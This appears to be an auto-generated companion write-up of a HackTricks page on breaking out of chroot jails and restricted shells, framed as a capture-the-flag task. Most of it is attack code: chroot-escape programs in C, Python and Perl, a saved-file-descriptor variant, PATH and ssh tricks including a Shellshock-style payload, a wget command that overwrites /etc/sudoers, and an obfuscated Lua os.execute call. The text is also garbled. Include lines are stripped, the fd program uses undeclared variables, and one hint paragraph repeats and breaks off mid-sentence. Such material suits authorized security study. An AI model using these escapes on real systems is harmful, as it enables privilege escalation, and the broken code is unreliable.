# Escaping from Jails

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D80129742AE1F9AA`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/escaping-from-limited-bash.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/escaping-from-limited-bash.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Search in https://gtfobins.github.io/ if you can execute any binary with "Shell" property

## Concept

Search in https://gtfobins.github.io/ if you can execute any binary with "Shell" property

## Objective

Reproduce the documented solution for Escaping from Jails and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Root + CWD
- Root + CWD (command 2)
- Root + CWD (command 3)
- Root + Saved fd

## Tools

wget, netcat, python, file

## Phases

### analysis: Root + CWD

{% hint style="warning" %} If you are root inside a chroot you can escape creating another chroot. This because 2 chroots cannot coexists (in Linux), so if you create a folder and then create a new chroot on that new folder being you outside of it, you will now be outside of the new chroot and therefore you will be in the FS. This occurs because usually chroot DOESN'T move your working directory to the indicated one, so you can create a chroot but e outside of it. {% endhint %} Usually you won't

```c
#include 
#include 
#include 

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

### analysis: Root + CWD (command 2)

{% hint style="warning" %} If you are root inside a chroot you can escape creating another chroot. This because 2 chroots cannot coexists (in Linux), so if you create a folder and then create a new chroot on that new folder being you outside of it, you will now be outside of the new chroot and therefore you will be in the FS. This occurs because usually chroot DOESN'T move your working directory to the indicated one, so you can create a chroot but e outside of it. {% endhint %} Usually you won't

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

### analysis: Root + CWD (command 3)

{% hint style="warning" %} If you are root inside a chroot you can escape creating another chroot. This because 2 chroots cannot coexists (in Linux), so if you create a folder and then create a new chroot on that new folder being you outside of it, you will now be outside of the new chroot and therefore you will be in the FS. This occurs because usually chroot DOESN'T move your working directory to the indicated one, so you can create a chroot but e outside of it. {% endhint %} Usually you won't

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

### analysis: Root + Saved fd

{% hint style="warning" %} This is similar to the previous case, but in this case the attacker stores a file descriptor to the current directory and then creates the chroot in a new folder. Finally, as he has access to that FD outside of the chroot, he access it and he escapes. {% endhint %} C: break_chroot.c

```c
#include 
#include 
#include 

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);  
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

### enumeration: Enumeration

Get info about the jail:

```bash
echo $SHELL
echo $PATH
env
export
pwd
```

### analysis: Modify PATH

Check if you can modify the PATH env variable

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### analysis: Create script

Check if you can create an executable file with _/bin/bash_ as content

```bash
red /bin/bash
w wx/path #Write /bin/bash in a writable and executable path
```

### analysis: Get bash from SSH

If you are accessing via ssh you can use this trick to execute a bash shell:

```bash
ssh -t user@ bash # Get directly an interactive shell
ssh user@ -t "bash --noprofile -i"
ssh user@ -t "() { :; }; sh -i "
```

### analysis: Wget

You can overwrite for example sudoers file

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### analysis: Lua Jails

In this page you can find the global functions you have access to inside lua: https://www.gammon.com.au/scripts/doc.php?general=lua\_base Eval with command execution: Some tricks to call functions of a library without using dots: Enumerate functions of a library: Note that every time you execute the previous one liner in a different lua environment the order of the functions change. Therefore if you need to execute one specific function you can perform a brute force attack loading different lua

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

### analysis: Lua Jails (command 2)

In this page you can find the global functions you have access to inside lua: https://www.gammon.com.au/scripts/doc.php?general=lua\_base Eval with command execution: Some tricks to call functions of a library without using dots: Enumerate functions of a library: Note that every time you execute the previous one liner in a different lua environment the order of the functions change. Therefore if you need to execute one specific function you can perform a brute force attack loading different lua

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

### analysis: Lua Jails (command 3)

In this page you can find the global functions you have access to inside lua: https://www.gammon.com.au/scripts/doc.php?general=lua\_base Eval with command execution: Some tricks to call functions of a library without using dots: Enumerate functions of a library: Note that every time you execute the previous one liner in a different lua environment the order of the functions change. Therefore if you need to execute one specific function you can perform a brute force attack loading different lua

```bash
for k,v in pairs(string) do print(k,v) end
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/escaping-from-limited-bash.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/escaping-from-limited-bash.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
